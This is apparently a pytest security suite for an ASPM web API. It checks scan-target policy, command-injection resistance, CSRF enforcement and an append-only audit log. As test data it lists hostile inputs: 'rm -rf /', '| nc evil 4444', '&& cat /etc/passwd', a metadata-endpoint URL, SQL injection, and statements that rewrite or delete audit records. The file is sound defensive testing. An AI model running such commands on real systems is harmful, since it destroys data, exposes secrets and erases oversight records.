    assert row.actor_username == "operuser" and row.request_id == r.json()["meta"]["request_id"]
    assert world.scan_count() == 1


VIOLATIONS = [
    ("an address that does not belong to the asset", dict(asset_id="billing-portal", scanner="nuclei", profile="standard", target="https://evil.example.net")),
    ("the production address with a pre-production profile", dict(asset_id="billing-portal", scanner="nuclei", profile="standard", target="https://app.example.com")),
    ("an intrusive profile that is not allowed on production", dict(asset_id="prod-only", scanner="nuclei", profile="standard")),
    ("a profile the tool does not have", dict(asset_id="billing-portal", scanner="nuclei", profile="full-attack")),
    ("a tool that does not exist", dict(asset_id="billing-portal", scanner="metasploit", profile="standard")),
    ("a tool the asset is not tagged for", dict(asset_id="billing-portal", scanner="zap", profile="baseline")),
    ("an active scanner without a recorded authorisation", dict(asset_id="zap-noauth", scanner="zap", profile="baseline")),
    ("a paused asset", dict(asset_id="paused-app", scanner="nuclei", profile="passive")),
    ("a target in a link-local range", dict(asset_id="billing-portal", scanner="nuclei", profile="standard", target="http://169.254.169.254/latest/meta-data")),
    ("a file URL as target", dict(asset_id="billing-portal", scanner="nuclei", profile="standard", target="file:///etc/passwd")),
]


@pytest.mark.parametrize("label,body", VIOLATIONS, ids=[v[0] for v in VIOLATIONS])
def test_s56_10_unauthorised_targets_and_profiles_are_refused_with_422_and_leave_no_trace(world, label, body):
    b = world.b(world.oper)
    r = launch(b, **body)
    assert r.status_code in (422, 404), (label, r.status_code, r.text)
    err = error_of(r)
    if r.status_code == 422:
        assert err["code"] == "SCAN_POLICY_VIOLATION", (label, err)
        assert err["details"][0]["code"] in POLICY_CODES, (label, err["details"])        # a code errors.json documents
    assert world.scan_count() == 0                                                         # nothing queued for the daemon
    assert not world.db.scalars(select(ScanRequestLink)).all()                             # no user link for a refused scan
    failed = audit_rows(world.db, action="scan.request", outcome="failure")
    assert len(failed) == 1 and failed[0].actor_username == "operuser"


def test_s56_10_unknown_assets_and_duplicates_use_the_other_documented_codes(world):
    b = world.b(world.oper)
    r = launch(b, asset_id="no-such-asset", scanner="nuclei", profile="standard")
    assert r.status_code == 404 and error_of(r)["code"] == "NOT_FOUND"
    assert launch(b, asset_id="billing-portal", scanner="nuclei", profile="standard").status_code == 202
    r = launch(b, asset_id="billing-portal", scanner="nuclei", profile="standard")
    assert r.status_code == 409 and error_of(r)["code"] == "CONFLICT"
    assert world.scan_count() == 1


def test_s56_10_the_403_comes_first_and_the_policy_never_runs_for_a_user_without_the_permission(world):
    for user in (world.viewer,):
        for label, body in VIOLATIONS[:4]:
            r = launch(world.b(user), **body)
            assert r.status_code == 403, label                       # not 422: a viewer learns nothing about the policy
    assert not audit_rows(world.db, action="scan.request")


def test_s56_10_malformed_launch_bodies_are_422_and_inert(world):
    b = world.b(world.oper)
    for body in ({}, {"asset_id": "billing-portal"}, {"asset_id": 1, "scanner": "nuclei", "profile": "standard"},
                 {"asset_id": "billing-portal", "scanner": "nuclei", "profile": "standard", "extra": "x"},
                 {"asset_id": ["a"], "scanner": "nuclei", "profile": "standard"}):
        assert launch(b, **body).status_code == 422, body
    r = b.c.post("/api/v1/scans", content=b"{not json", headers={"X-CSRF-Token": b.csrf, "Content-Type": "application/json"})
    assert r.status_code == 422
    assert world.scan_count() == 0


def test_s56_10_the_launch_needs_csrf_like_every_other_write(world):
    b = world.b(world.oper)
    r = b.req("POST", "/scans", json=dict(asset_id="billing-portal", scanner="nuclei", profile="standard"), csrf=False)
    assert r.status_code == 403 and error_of(r)["details"] == [{"reason": "csrf"}]
    assert world.scan_count() == 0


# =====================================================================================================================
# S56-11 arbitrary command injection: the commands route (REFERENCE implementation, see the module docstring)
# =====================================================================================================================

COMMAND_REGISTRY = {
    "enrich.status": {"permission": "commands.read", "argv": ["aspm", "enrich", "status"], "params": []},
    "assets.sync": {"permission": "commands.execute", "argv": ["aspm", "assets", "sync"], "params": [
        {"name": "dry_run", "type": "boolean", "required": False}, {"name": "limit", "type": "integer", "required": False},
        {"name": "mode", "type": "enum", "values": ["fast", "full"], "required": True},
        {"name": "note", "type": "string", "required": False}]},
}


class RecordingRunner:
    """Stands in for the process runner. It only accepts an argument LIST; there is no shell string to inject into."""

    def __init__(self):
        self.calls = []

    def run(self, argv):
        assert isinstance(argv, list) and all(isinstance(a, str) for a in argv), "argv must be a list of strings"
        self.calls.append(list(argv))
        return "ok"


def _commands_app(world, runner):
    from fastapi import APIRouter, Request
    from aspm_api.security import audit_record
    from aspm_api.security.deps import CurrentUser
    from pydantic import BaseModel, ConfigDict
    route_perm = SPEC["paths"]["/commands/{id}/execute"]["post"]["x-permission"]        # taken from the contract
    r = APIRouter()

    class Body(BaseModel):
        model_config = ConfigDict(extra="forbid")
        parameters: dict = {}

    def bad(field, reason):
        return ApiError("VALIDATION_ERROR", "Invalid input.", details=[{"field": field, "reason": reason}])

    @r.post("/commands/{id}/execute", status_code=202)
    def execute(id: str, body: Body, request: Request, user: CurrentUser = Depends(require_permission(route_perm))):
        entry = COMMAND_REGISTRY.get(id)
        if entry is None:
            raise ApiError("NOT_FOUND", "Command not found.")
        if entry["permission"] not in user.permissions:                                   # the stricter permission decides
            audit_record("authz.check", "permission", entry["permission"], "denied", {"command": id})
            raise ApiError("FORBIDDEN", "You do not have permission to do this.", details=[{"reason": "missing_permission"}])
        known = {p["name"]: p for p in entry["params"]}
        for name in body.parameters:
            if name not in known:
                raise bad(f"parameters.{name}", "unknown parameter")
        argv = list(entry["argv"])
        for p in entry["params"]:
            if p["name"] not in body.parameters:
                if p["required"]:
                    raise bad(f"parameters.{p['name']}", "required")
                continue
            v = body.parameters[p["name"]]
            ok = {"boolean": isinstance(v, bool), "integer": isinstance(v, int) and not isinstance(v, bool),
                  "enum": isinstance(v, str) and v in p.get("values", []),
                  "string": isinstance(v, str) and len(v) <= 200 and "\x00" not in v}[p["type"]]
            if not ok:
                raise bad(f"parameters.{p['name']}", f"must be a valid {p['type']}")
            argv.append(f"--{p['name']}={v}")                                             # one argv element; never a shell string
        out = runner.run(argv)
        audit_record("command.execute", "command", id, "success", {"parameters": sorted(body.parameters)})
        return {"data": {"id": "cmd-1", "command_id": id, "status": "queued"}, "meta": {"request_id": request.state.request_id}}

    @r.get("/commands")
    def list_commands(request: Request, user: CurrentUser = Depends(require_permission("commands.read"))):
        data = [{"id": cid, "description": cid, "permission": e["permission"], "timeout_seconds": 30, "single_flight": False,
                 "available": True, "unavailable_reason": None,
                 "parameters": [{"name": q["name"], "type": q["type"], "required": q["required"], "description": q["name"],
                                 **({"values": q["values"]} if q["type"] == "enum" else {})} for q in e["params"]]}
                for cid, e in COMMAND_REGISTRY.items()]
        return {"data": data, "meta": {"request_id": request.state.request_id}}

    world.app.include_router(r, prefix="/api/v1")
    return runner


@pytest.fixture
def commands(world):
    runner = RecordingRunner()
    _commands_app(world, runner)
    return runner


@pytest.mark.parametrize("bad_id", ["nope", "../../etc/passwd", "enrich.status; rm -rf /", "enrich.status && id", "$(id)", "`id`",
                                    "enrich.status%00", "enrich.status%0Aid", "enrich.status%0d%0aX-Injected:%201", "ENRICH.STATUS", "enrich.status ", "..", "*", "assets.sync|cat"])
def test_s56_11_unknown_command_ids_are_rejected_and_nothing_runs(world, commands, bad_id):
    admin = world.b(world.root)
    r = admin.post(f"/commands/{bad_id}/execute", {"parameters": {}})
    assert r.status_code in (404, 405), (bad_id, r.status_code)
    assert commands.calls == []


@pytest.mark.parametrize("params", [
    {"surprise": 1}, {"mode": "fast", "shell": "id"}, {"mode": "fast", "dry_run": True, "__proto__": {}}, {"mode": "fast", "limit; id": 1},
    {"mode": "fast", "note": "ok", "constructor": "x"}])
def test_s56_11_unknown_parameters_are_rejected(world, commands, params):
    r = world.b(world.root).post("/commands/assets.sync/execute", {"parameters": params})
    assert r.status_code == 422 and error_of(r)["code"] == "VALIDATION_ERROR" and "unknown parameter" in r.text
    assert commands.calls == []


@pytest.mark.parametrize("params", [
    {"mode": "fast; id"}, {"mode": "FAST"}, {"mode": ["fast"]}, {"mode": "fast", "limit": "5; id"}, {"mode": "fast", "limit": 1.5},
    {"mode": "fast", "limit": True}, {"mode": "fast", "dry_run": "true"}, {"mode": "fast", "dry_run": 1}, {"mode": "fast", "note": 5},
    {"mode": "fast", "note": "x" * 201}, {"mode": "fast", "note": "a\x00b"}, {"mode": "fast", "note": {"$ne": 1}}, {}])
def test_s56_11_values_of_the_wrong_type_or_outside_the_enum_are_rejected(world, commands, params):
    r = world.b(world.root).post("/commands/assets.sync/execute", {"parameters": params})
    assert r.status_code == 422, params
    assert commands.calls == []


@pytest.mark.parametrize("payload", ["; id", "$(id)", "`id`", "&& cat /etc/passwd", "| nc evil 4444", "'; DROP TABLE users;--", "\n--force", "--output=/etc/cron.d/x", "../../x"])
def test_s56_11_shell_metacharacters_in_a_string_are_data_not_code(world, commands, payload):
    r = world.b(world.root).post("/commands/assets.sync/execute", {"parameters": {"mode": "fast", "note": payload}})
    assert r.status_code == 202
    (argv,) = commands.calls
    assert argv == ["aspm", "assets", "sync", "--mode=fast", f"--note={payload}"]          # the payload is ONE argument, verbatim
    assert len(argv) == 5


def test_s56_11_the_body_itself_is_strict(world, commands):
    admin = world.b(world.root)
    for body in ({"parameters": {}, "extra": 1}, {"parameters": "mode=fast"}, {"parameters": ["fast"]}, {"cmd": "id"}):
        assert admin.post("/commands/enrich.status/execute", body).status_code == 422, body
    r = admin.c.post("/api/v1/commands/enrich.status/execute", content=b"parameters=1", headers={"X-CSRF-Token": admin.csrf, "Content-Type": "text/plain"})
    assert r.status_code == 422
    assert commands.calls == []


def test_s56_11_a_registry_entrys_own_permission_decides_when_it_is_stricter(world, commands):
    oper = world.b(world.oper)                                   # has commands.read (the route), not commands.execute (the entry)
    assert oper.post("/commands/enrich.status/execute", {"parameters": {}}).status_code == 202
    r = oper.post("/commands/assets.sync/execute", {"parameters": {"mode": "fast"}})
    assert r.status_code == 403 and error_of(r)["details"] == [{"reason": "missing_permission"}]
    assert world.b(world.viewer).post("/commands/enrich.status/execute", {"parameters": {}}).status_code == 403    # no commands.read
    assert world.b(world.root).post("/commands/assets.sync/execute", {"parameters": {"mode": "full", "dry_run": True}}).status_code == 202
    assert [c[2] for c in commands.calls] == ["status", "sync"]
    assert len(audit_rows(world.db, action="authz.check", outcome="denied")) == 2


def test_s56_11_commands_need_csrf_and_a_session_and_are_audited_without_values(world, commands):
    admin = world.b(world.root)
    assert admin.req("POST", "/commands/enrich.status/execute", json={"parameters": {}}, csrf=False).status_code == 403
    anon = world.new_browser()
    anon.get("/auth/me")
    assert anon.post("/commands/enrich.status/execute", {"parameters": {}}).status_code == 401
    admin.post("/commands/assets.sync/execute", {"parameters": {"mode": "fast", "note": "super secret note value"}})
    (row,) = audit_rows(world.db, action="command.execute")
    assert row.metadata_ == {"parameters": ["mode", "note"]} and "super secret" not in json.dumps(row.metadata_)
    assert commands.calls and "--note=super secret note value" in commands.calls[-1]


class Caller:
    """A client with explicit cookies and CSRF header; works against any composed app."""

    def __init__(self, app, issued=None):
        self.c = TestClient(app, base_url="https://testserver", raise_server_exceptions=False)
        self.issued = issued

    def req(self, method, path, json=None, csrf=True, headers=None, raw=None):
        h = dict(headers or {})
        if self.issued:
            h["Cookie"] = f"aspm_session={self.issued.token}; aspm_csrf={self.issued.csrf}"
            if csrf:
                h.setdefault("X-CSRF-Token", self.issued.csrf)
        if raw is not None:
            return self.c.request(method, "/api/v1" + path, content=raw, headers=h)
        return self.c.request(method, "/api/v1" + path, json=json, headers=h)


WRONG_VALUES = {"boolean": ["yes", "true", 1, 0, None, [True]], "integer": ["5; id", "5", True, 1.5, None, [1]],
                "string": [5, True, ["a"], {"$ne": 1}, 1.5], "enum": ["zzz-not-a-value", ["x"], 5, True, {"a": 1}]}
INJECTION_IDS = ["nope", "../../etc/passwd", "x; id", "$(id)", "`id`", "a%00b", "a%0Ab", "..", "*", "a|b", "a&&b"]


def assert_commands_surface_is_safe(admin, operator, viewer, anon, db):
    """Only INVALID requests are sent, so a correct implementation never runs anything. Used for the reference route
    and, in the combined tree, for the real one."""
    listed = admin.req("GET", "/commands")
    assert listed.status_code == 200, listed.text
    defs = listed.json()["data"]
    assert defs, "no commands are registered"
    for bad_id in INJECTION_IDS:
        r = admin.req("POST", f"/commands/{bad_id}/execute", json={"parameters": {}})
        assert r.status_code in (404, 405), (bad_id, r.status_code)
    for d in defs:
        url, ok = f"/commands/{d['id']}/execute", {422, 501}                   # 501: listed as unavailable (credential missing)
        r = admin.req("POST", url, json={"parameters": {"definitely_not_a_parameter": "x"}})
        assert r.status_code in ok, (d["id"], "unknown parameter", r.status_code)
        r = admin.req("POST", url, json={"parameters": {}, "extra_key": 1})
        assert r.status_code in ok, (d["id"], "extra body key", r.status_code)
        r = admin.req("POST", url, json={"cmd": "id"})
        assert r.status_code in ok, (d["id"], "foreign body", r.status_code)
        r = admin.req("POST", url, json=None, raw=b"parameters=1", headers={"Content-Type": "text/plain"})
        assert r.status_code in ok, (d["id"], "not json", r.status_code)
        for q in d["parameters"]:
            for bad in WRONG_VALUES[q["type"]]:
                r = admin.req("POST", url, json={"parameters": {q["name"]: bad}})
                assert r.status_code in ok, (d["id"], q["name"], q["type"], repr(bad), r.status_code)
                if d["available"] and r.status_code != 501:
                    assert r.json()["error"]["code"] == "VALIDATION_ERROR"
        for q in d["parameters"]:                                                 # a missing required parameter
            if q["required"]:
                assert admin.req("POST", url, json={"parameters": {}}).status_code in ok, (d["id"], q["name"])
        # CSRF applies to execution like to every other write
        r = admin.req("POST", url, json={"parameters": {}}, csrf=False)
        assert r.status_code == 403 and r.json()["error"]["details"] == [{"reason": "csrf"}], d["id"]
        # not allowed to know the command at all without a session or without the route permission
        assert anon.req("POST", url, json={"parameters": {}}).status_code == 401
        assert viewer.req("POST", url, json={"parameters": {}}).status_code == 403
        r = operator.req("POST", url, json={"parameters": {"definitely_not_a_parameter": "x"}})
        assert r.status_code in (403, 422, 501), (d["id"], "operator", r.status_code)       # never accepted
    assert viewer.req("GET", "/commands").status_code == 403 and anon.req("GET", "/commands").status_code == 401
    ran = [r for r in audit_rows(db) if r.action.startswith("command.") and r.outcome == "success"]
    assert ran == [], "an invalid request was executed"


def test_s56_11_the_commands_surface_is_safe_reference_route(world, commands):
    admin, oper, viewer = (Caller(world.app, world.kit.full_login(u)) for u in (world.root, world.oper, world.viewer))
    assert_commands_surface_is_safe(admin, oper, viewer, Caller(world.app), world.db)
    assert commands.calls == []                                                 # nothing was ever handed to the runner


def test_s56_11_real_commands_router(real_app):
    """The same checks against the REAL router of the combined tree. It must run there: set ASPM_REQUIRE_REAL_COMMANDS=1
    (the coordinator's run does) and an absent router becomes a FAILURE instead of a skip."""
    import os
    app, _ = real_app
    if ("/commands/{id}/execute", "post") not in implemented(app):
        if os.environ.get("ASPM_REQUIRE_REAL_COMMANDS") == "1":
            pytest.fail("ASPM_REQUIRE_REAL_COMMANDS=1 but the combined app has no /commands/{id}/execute route")
        pytest.skip("this tree has no commands router yet; set ASPM_REQUIRE_REAL_COMMANDS=1 where it must exist")
    from aspm_api.identity.users import create_role, create_user
    with dbmod.get_sessionmaker()() as db:
        for name in ("administrator", "operator", "viewer"):
            create_role(db, name=name, permissions=REGISTRY.active if name == "administrator" else REGISTRY.default_roles[name])
        callers = {}
        for name in ("administrator", "operator", "viewer"):
            u = create_user(db, username=f"cmd{name}", display_name=name, password=PW, role_names=[name])
            callers[name] = Caller(app, sessions.create_session(db, u, SessionState.AUTHENTICATED))
    with dbmod.get_sessionmaker()() as db:
        assert_commands_surface_is_safe(callers["administrator"], callers["operator"], callers["viewer"], Caller(app), db)


# =====================================================================================================================
# S56-12 CSRF attempt
# =====================================================================================================================

def test_s56_12_every_write_route_of_the_real_app_rejects_a_missing_or_wrong_csrf_token(real_app):
    app, _ = real_app
    from aspm_api.identity.users import create_role, create_user
    with dbmod.get_sessionmaker()() as db:
        create_role(db, name="administrator", permissions=REGISTRY.active)
        admin = create_user(db, username="csrfadmin", display_name="A", password=PW, role_names=["administrator"])
    impl = implemented(app)
    writes = [(p, m) for p, m, op in contract_routes() if m in UNSAFE and (p, m) in impl and op.get("x-access") != "public"]
    assert len(writes) >= 15, writes
    c = TestClient(app, base_url="https://testserver", raise_server_exceptions=False)
    attacker = "attacker-chosen-token-value-1234567890"

    def call(m, url, session_token, cookie_csrf, header_csrf):
        h = {"Cookie": f"aspm_session={session_token}; aspm_csrf={cookie_csrf}"}
        if header_csrf is not None:
            h["X-CSRF-Token"] = header_csrf
        return c.request(m.upper(), url, json={}, headers=h)

    for path, m in writes:
        url = "/api/v1" + fill(path)
        with dbmod.get_sessionmaker()() as db:                  # a fresh session per route: the valid-token probe at the
            u = db.scalar(select(User).where(User.username == "csrfadmin"))   # end really runs (logout, password change ...)
            mine = sessions.create_session(db, u, SessionState.AUTHENTICATED)
            other = sessions.create_session(db, u, SessionState.AUTHENTICATED)
        for label, cookie_csrf, header_csrf in (("no header", mine.csrf, None), ("empty header", mine.csrf, ""),
                                                ("wrong header", mine.csrf, "forged"),
                                                ("the other session's token", mine.csrf, other.csrf),
                                                ("attacker sets both cookie and header", attacker, attacker),
                                                ("a session token in the header", mine.csrf, mine.token)):
            r = call(m, url, mine.token, cookie_csrf, header_csrf)
            assert r.status_code == 403 and error_of(r)["details"] == [{"reason": "csrf"}], (m.upper(), path, label, r.status_code)
        ok = call(m, url, mine.token, mine.csrf, mine.csrf)
        assert not (ok.status_code == 403 and error_of(ok).get("details") == [{"reason": "csrf"}]), (m, path)


def test_s56_12_the_public_write_routes_use_the_anonymous_double_submit(real_app):
    app, _ = real_app
    for path in ("/auth/login", "/setup/bootstrap"):
        c = TestClient(app, base_url="https://testserver", raise_server_exceptions=False)
        c.get("/api/v1/auth/me")
        body = {"username": "someone", "password": "x" * 20}
        assert c.post("/api/v1" + path, json=body).status_code == 403                         # cookie but no header
        assert c.post("/api/v1" + path, json=body, headers={"X-CSRF-Token": "forged"}).status_code == 403
        c2 = TestClient(app, base_url="https://testserver", raise_server_exceptions=False)    # no cookie at all
        assert c2.post("/api/v1" + path, json=body, headers={"X-CSRF-Token": "anything"}).status_code == 403
        right = c.post("/api/v1" + path, json=body, headers={"X-CSRF-Token": c.cookies.get("aspm_csrf")})
        assert right.status_code != 403 or error_of(right)["details"] != [{"reason": "csrf"}]


def test_s56_12_get_requests_change_nothing(world):
    b = world.b(world.root)
    before = (world.db.scalar(text("select count(*) from users")), world.db.scalar(text("select count(*) from sessions")),
              world.scan_count())
    for path in ("/users", "/roles", "/permissions", "/settings", "/auth/me", "/auth/sessions", "/scans", "/scans/tools"):
        b.get(path + ("?disable=1&delete=1&role=administrator" if path == "/users" else ""))
    world.db.expire_all()
    after = (world.db.scalar(text("select count(*) from users")), world.db.scalar(text("select count(*) from sessions")),
             world.scan_count())
    assert before == after
    assert b.get(f"/users/{world.oper.id}/disable").status_code in (404, 405)               # no state change by GET


def test_s56_12_cookie_attributes_make_cross_site_use_hard(world):
    b = world.new_browser()
    b.get("/auth/me")
    r = b.post("/auth/login", {"username": "viewuser", "password": PW})
    cookies = {c.split("=")[0]: c.lower() for c in r.headers.get_list("set-cookie")} if hasattr(r.headers, "get_list") else \
        {v.split("=")[0]: v.lower() for k, v in r.headers.multi_items() if k.lower() == "set-cookie"}
    s = cookies["aspm_session"]
    assert "httponly" in s and "secure" in s and "samesite=lax" in s and "path=/" in s
    assert "domain=" not in s                                                                  # host-only: not shared with subdomains
    c = cookies["aspm_csrf"]
    assert "secure" in c and "samesite=lax" in c and "httponly" not in c


def test_s56_12_a_cross_origin_form_post_cannot_carry_the_header(world):
    """A cross-site HTML form can send cookies (SameSite aside) but cannot set a custom header: the write must fail."""
    b = world.b(world.oper)
    r = b.c.post("/api/v1/scans", content=b'{"asset_id":"billing-portal","scanner":"nuclei","profile":"standard"}',
                 headers={"Content-Type": "text/plain", "Origin": "https://evil.example"})
    assert r.status_code == 403 and error_of(r)["details"] == [{"reason": "csrf"}]
    assert world.scan_count() == 0


def test_s56_12_csrf_failures_are_audited(world):
    b = world.b(world.oper)
    b.req("POST", "/scans", json={}, csrf=False)
    b.req("POST", "/auth/logout", csrf=False)
    rows = audit_rows(world.db, action="auth.csrf", outcome="denied")
    assert len(rows) == 2 and all(r.actor_username == "operuser" for r in rows)


# =====================================================================================================================
# S56-13 audit log modification attempt: UPDATE and DELETE must fail
# =====================================================================================================================

@pytest.fixture
def some_audit_rows(world):
    world.b(world.oper).post("/scans", json={})
    world.b(world.viewer).get("/users")
    assert len(audit_rows(world.db)) >= 2
    return world.db


ATTACKS = [
    "UPDATE audit_events SET outcome = 'success'",
    "UPDATE audit_events SET actor_username = 'someone-else' WHERE action = 'authz.check'",
    "UPDATE audit_events SET metadata = '{}'",
    "UPDATE audit_events SET occurred_at = '2000-01-01 00:00:00'",
    "UPDATE audit_events SET id = upper(id)",
    "DELETE FROM audit_events",
    "DELETE FROM audit_events WHERE outcome = 'denied'",
    "DELETE FROM audit_events WHERE action LIKE 'auth.%'",
]


@pytest.mark.parametrize("sql", ATTACKS)
def test_s56_13_update_and_delete_fail_in_the_database(some_audit_rows, sql):
    db = some_audit_rows
    before = db.execute(text("SELECT id, action, outcome, actor_username FROM audit_events ORDER BY id")).all()
    with pytest.raises(DBAPIError, match="append-only"):
        db.execute(text(sql))
    db.rollback()
    assert db.execute(text("SELECT id, action, outcome, actor_username FROM audit_events ORDER BY id")).all() == before


def test_s56_13_the_orm_cannot_change_or_remove_a_row_either(some_audit_rows):
    db = some_audit_rows
    row = db.scalars(select(AuditEvent)).first()
    original = row.outcome
    row.outcome = "success" if original != "success" else "failure"
    with pytest.raises(DBAPIError, match="append-only"):
        db.commit()
    db.rollback()
    db.delete(db.scalars(select(AuditEvent)).first())
    with pytest.raises(DBAPIError, match="append-only"):
        db.commit()
    db.rollback()
    assert db.get(AuditEvent, row.id).outcome == original


def test_s56_13_a_rewrite_cannot_be_smuggled_in_as_delete_and_insert(some_audit_rows):
    db = some_audit_rows
    first = db.execute(text("SELECT id FROM audit_events ORDER BY id")).scalars().first()
    with pytest.raises(DBAPIError, match="append-only"):
        db.execute(text("DELETE FROM audit_events WHERE id = :i"), {"i": first})
    db.rollback()
    with pytest.raises(DBAPIError):
        db.execute(text("INSERT INTO audit_events (id, occurred_at, action, resource_type, outcome) VALUES (:i, '2026-01-01 00:00:00', 'a.b', 'c', 'success')"),
                   {"i": first})                                                        # same id: refused, not replaced
    db.rollback()


def test_s56_13_the_api_has_no_way_to_write_audit_events(world):
    admin = world.b(world.root)
    for path in ("/audit", "/audit/1", "/audit/clear", "/audit/purge", "/audit/export"):
        for m in ("POST", "PUT", "PATCH", "DELETE"):
            r = admin.req(m, path, json={})
            assert r.status_code in (404, 405), (m, path, r.status_code)
    writes = [(m, p) for p, m, op in contract_routes() if p.startswith("/audit") and m != "get"]
    assert writes == []
    assert admin.get("/audit").status_code == 200


def test_s56_13_the_audit_trail_survives_a_rolled_back_request(world):
    b = world.b(world.viewer)
    b.get("/users")                                                                       # denied: the request ends in 403
    assert len(audit_rows(world.db, action="authz.check", outcome="denied")) == 1


def test_s56_13_the_old_row_removal_path_exists_only_in_the_owner_command(some_audit_rows):
    """The one sanctioned delete is aspm_api.identity.audit_purge (tested in test_audit_purge.py): it needs the owner
    role, the retention setting and rows older than 90 days. Nothing in the API or the application reaches it."""
    import aspm_api.identity as identity_pkg
    src = "\n".join(p.read_text() for p in Path(identity_pkg.__file__).parent.glob("*.py") if p.name != "audit_purge.py")
    assert not re.search(r"delete\(\s*AuditEvent|DELETE FROM audit_events|query\(AuditEvent\)\.delete", src)
